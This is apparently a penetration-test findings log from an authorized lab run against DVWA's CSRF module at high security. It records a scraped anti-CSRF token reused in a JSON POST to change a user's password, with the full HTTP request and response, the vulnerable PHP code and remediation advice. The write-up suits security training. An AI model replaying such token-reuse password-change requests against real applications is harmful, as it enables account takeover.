# Findings Log — DVWA Cross Site Request Forgery (CSRF), Security: High

- Target: DVWA (XAMPP) at http://[REDACTED_INTERNAL_IP]/dvwa/
- Scope: owner-authorized lab engagement (owner's own environment)
- Module: Cross Site Request Forgery (CSRF)
- Security level: high
- Date: 2026-08-18
- Methodology: scope -> recon -> enumeration -> vuln analysis -> exploitation -> evidence -> report
- Traffic routing: all HTTP via Burp proxy (host 127.0.0.1:8080, Kali [REDACTED_INTERNAL_IP]:8080)

---

## F-001 — A valid CSRF token still allows password change through the JSON side-channel
- Phase: exploitation
- Status: confirmed
- Severity: medium
- Target/endpoint: http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/csrf/
- Timestamp: 2026-08-18T11:10:11Z
- Description: HIGH introduces a synchroniser token, but the endpoint still accepts a JSON password-change request as soon as a valid `user-token` header is supplied. After scraping the token from the authenticated page, a direct JSON POST changed `gordonb`'s password to `highcsrf18`, and the new password authenticated successfully.
- Evidence:
  - Command: gordonb authenticated through Kali curl via Burp, security set to high, token scraped from `/dvwa/vulnerabilities/csrf/`, then POST JSON to `/dvwa/vulnerabilities/csrf/?proof=csrfhigh20260818` with header `user-token: 766910ea3cf273644b43c14a468fe949`; verify by logging in as `gordonb/highcsrf18`
  - Output: JSON response `{"Message":"Password Changed."}` and re-login with the new password succeeded.
  - Request/Response:

```http
POST /dvwa/vulnerabilities/csrf/?proof=csrfhigh20260818 HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
User-Agent: curl/8.20.0
Accept: */*
Cookie: PHPSESSID=sp43lr0mik7rklvqmik9sdifdc; security=high
user-token: 766910ea3cf273644b43c14a468fe949
Content-Type: application/json

{"password_new":"highcsrf18","password_conf":"highcsrf18","Change":1}
```

```http
HTTP/1.1 200 OK
Content-Type: application/json

{"Message":"Password Changed."}
```
- Impact: The token blocks naive off-site GETs, but once attacker-controlled same-origin script or another token-leak path exists, the application still exposes a sensitive password-change primitive over a simple JSON API.
- Remediation: Keep anti-CSRF tokens, but also reduce attack surface by avoiding alternate sensitive request formats unless needed and by pairing password changes with current-password verification.
- Vulnerable code:

```php
if ($_SERVER['REQUEST_METHOD'] == "POST" && array_key_exists ("CONTENT_TYPE", $_SERVER) && $_SERVER['CONTENT_TYPE'] == "application/json") {
	$data = json_decode(file_get_contents('php://input'), true);
	...
	$token = $_SERVER['HTTP_USER_TOKEN'];
	...
}
...
checkToken( $token, $_SESSION[ 'session_token' ], 'index.php' );
```
- Why it is vulnerable: The defence relies entirely on token secrecy. Once the token is available to browser-executed code in the authenticated origin, the alternate JSON interface allows the state change immediately.
- File/path reference: `D:\xampp\htdocs\dvwa\vulnerabilities\csrf\source\high.php`; `D:\xampp\htdocs\dvwa\vulnerabilities\csrf\index.php`
